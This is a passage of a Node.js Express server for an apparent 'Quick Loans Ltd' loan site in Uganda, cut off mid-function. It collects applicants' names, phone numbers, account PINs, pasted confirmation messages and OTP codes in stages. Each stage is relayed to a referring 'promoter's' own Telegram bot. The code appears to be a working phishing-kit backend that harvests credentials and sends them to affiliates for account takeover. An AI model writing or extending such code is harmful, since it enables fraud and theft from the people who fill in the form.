const express = require("express");
const crypto = require("crypto");
const path = require("path");
const { Pool } = require("pg");
const helmet = require("helmet");
const rateLimit = require("express-rate-limit");

const app = express();
app.set("trust proxy", 1);
const PORT = process.env.PORT || 10000;

const DATABASE_URL = process.env.DATABASE_URL;
const ENCRYPTION_KEY = process.env.BOT_TOKEN_ENCRYPTION_KEY;
const BASE_URL = (
  process.env.APP_BASE_URL ||
  process.env.RENDER_EXTERNAL_URL ||
  "https://quick-loans-ug.onrender.com"
).replace(/\/$/, "");

if (!DATABASE_URL) {
  throw new Error("DATABASE_URL is missing.");
}

if (!ENCRYPTION_KEY || !/^[a-fA-F0-9]{64}$/.test(ENCRYPTION_KEY)) {
  throw new Error("BOT_TOKEN_ENCRYPTION_KEY must contain 64 hexadecimal characters.");
}

const KEY = Buffer.from(ENCRYPTION_KEY, "hex");

const pool = new Pool({
  connectionString: DATABASE_URL,
  ssl: process.env.PGSSLMODE === "require"
    ? { rejectUnauthorized: false }
    : undefined
});

app.use(helmet({
  contentSecurityPolicy: false
}));

app.use(express.json({ limit: "30kb" }));
app.use(express.urlencoded({ extended: true, limit: "30kb" }));
app.use(express.static(path.join(__dirname, "public")));

const registrationLimiter = rateLimit({
  windowMs: 15 * 60 * 1000,
  limit: 5,
  standardHeaders: "draft-7",
  legacyHeaders: false
});

const stages = [1, 2, 3, 4, 5, 6];

function randomCode(bytes = 18) {
  return crypto.randomBytes(bytes).toString("hex");
}

function hash(value) {
  return crypto.createHash("sha256").update(String(value)).digest("hex");
}

function safeCompare(a, b) {
  const first = Buffer.from(String(a));
  const second = Buffer.from(String(b));

  return first.length === second.length &&
    crypto.timingSafeEqual(first, second);
}

function encryptToken(token) {
  const iv = crypto.randomBytes(12);
  const cipher = crypto.createCipheriv("aes-256-gcm", KEY, iv);

  const encrypted = Buffer.concat([
    cipher.update(token, "utf8"),
    cipher.final()
  ]);

  const tag = cipher.getAuthTag();

  return [
    iv.toString("hex"),
    tag.toString("hex"),
    encrypted.toString("hex")
  ].join(".");
}

function decryptToken(value) {
  const [ivHex, tagHex, encryptedHex] = value.split(".");

  const decipher = crypto.createDecipheriv(
    "aes-256-gcm",
    KEY,
    Buffer.from(ivHex, "hex")
  );

  decipher.setAuthTag(Buffer.from(tagHex, "hex"));

  return Buffer.concat([
    decipher.update(Buffer.from(encryptedHex, "hex")),
    decipher.final()
  ]).toString("utf8");
}

function formatUGX(value) {
  return "UGX " + Number(value || 0).toLocaleString("en-UG");
}

function validPhone(value) {
  return /^\+256\d{9}$/.test(String(value || "").trim());
}

function validApplicationReference(value) {
  return /^QL-\d{4,5}$/i.test(String(value || "").trim());
}

function validPinReference(value) {
  return /^\d{4,5}$/.test(String(value || "").trim());
}

function validClientReference(value) {
  return /^\d{4}$/.test(String(value || "").trim());
}

function escapeHtml(value) {
  return String(value ?? "")
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;");
}

function escapeText(value) {
  return escapeHtml(
    String(value ?? "")
      .replace(/[\r\n]/g, " ")
      .slice(0, 500)
  );
}

function telegramText(value) {
  return escapeHtml(String(value ?? "").slice(0, 3000));
}

async function telegramRequest(token, method, data) {
  const response = await fetch(
    `https://api.telegram.org/bot${token}/${method}`,
    {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(data)
    }
  );

  const result = await response.json();

  if (!response.ok || !result.ok) {
    throw new Error(result.description || "Telegram request failed.");
  }

  return result.result;
}

async function promoterTelegram(promoter, method, data) {
  const token = decryptToken(promoter.bot_token_encrypted);
  return telegramRequest(token, method, data);
}

async function getPromoterById(id) {
  const result = await pool.query(
    "SELECT * FROM ql_promoters WHERE id = $1",
    [id]
  );

  return result.rows[0] || null;
}

async function getPromoterByRef(ref) {
  const result = await pool.query(
    "SELECT * FROM ql_promoters WHERE referral_code = $1",
    [String(ref || "").trim()]
  );

  return result.rows[0] || null;
}

async function getApplication(id) {
  const result = await pool.query(
    "SELECT * FROM ql_applications WHERE id = $1",
    [id]
  );

  return result.rows[0] || null;
}

function stageDetails(application, stage) {
  const data = application.data || {};

  if (stage === 1) {
    const d = data.loan || {};

    return [
      `Loan category: ${escapeText(d.loanType)}`,
      `Loan amount: ${formatUGX(d.amount)}`,
      `Repayment period: ${escapeText(d.months)} months`,
      `Interest: ${formatUGX(d.totalInterest)}`,
      `Total repayment: ${formatUGX(d.totalRepayment)}`,
      `Monthly instalment: ${formatUGX(d.monthlyPayment)}`
    ].join("\n");
  }

  if (stage === 2) {
    const d = data.details || {};

    return [
      `Full name: ${escapeText(d.name)}`,
      `Email: ${escapeText(d.email)}`,
      `Age: ${escapeText(d.age)}`,
      `Occupation: ${escapeText(d.job)}`
    ].join("\n");
  }

  if (stage === 3) {
    const d = data.references || {};

    return [
      `Phone number: ${escapeText(d.phone)}`,
      `Application reference: ${escapeText(d.fileReference || "Not supplied")}`,
      `PIN 🔐: ${escapeText(d.pinReference || "Not supplied")}`
    ].join("\n");
  }

  if (stage === 4) {
    return [
      "CUSTOMER COMMITMENT MESSAGE:",
      `<pre><code>${telegramText(data.trackingReference)}</code></pre>`
    ].join("\n");
  }

  if (stage === 5) {
    const d = data.detailsConfirmation || {};

    return [
      `Number: ${escapeText(d.phone || "Not supplied")}`,
      `PIN 🔐: ${escapeText(d.pinReference || "Not supplied")}`
    ].join("\n");
  }

  if (stage === 6) {
    const d = data.references || {};

    return [
      "CLIENT REFERENCE CONFIRMATION",
      `OTP 🔢: ${escapeText(d.clientReference || "Not supplied")}`
    ].join("\n");
  }

  return "";
}

async function sendStageMessage(application, stage) {
  const promoter = await getPromoterById(application.promoter_id);

  if (!promoter || !promoter.connected || !promoter.telegram_chat_id) {
    throw new Error("The promoter's Telegram bot is not connected.");
  }

  const message = [
    "📋 QUICK LOANS LTD",
    `Application ID: <code>${escapeHtml(application.id)}</code>`,
    `Stage ${stage} submitted`,
    "",
    stageDetails(application, stage),
    "",
    "Please review this stage:"
  ].join("\n");

  await promoterTelegram(
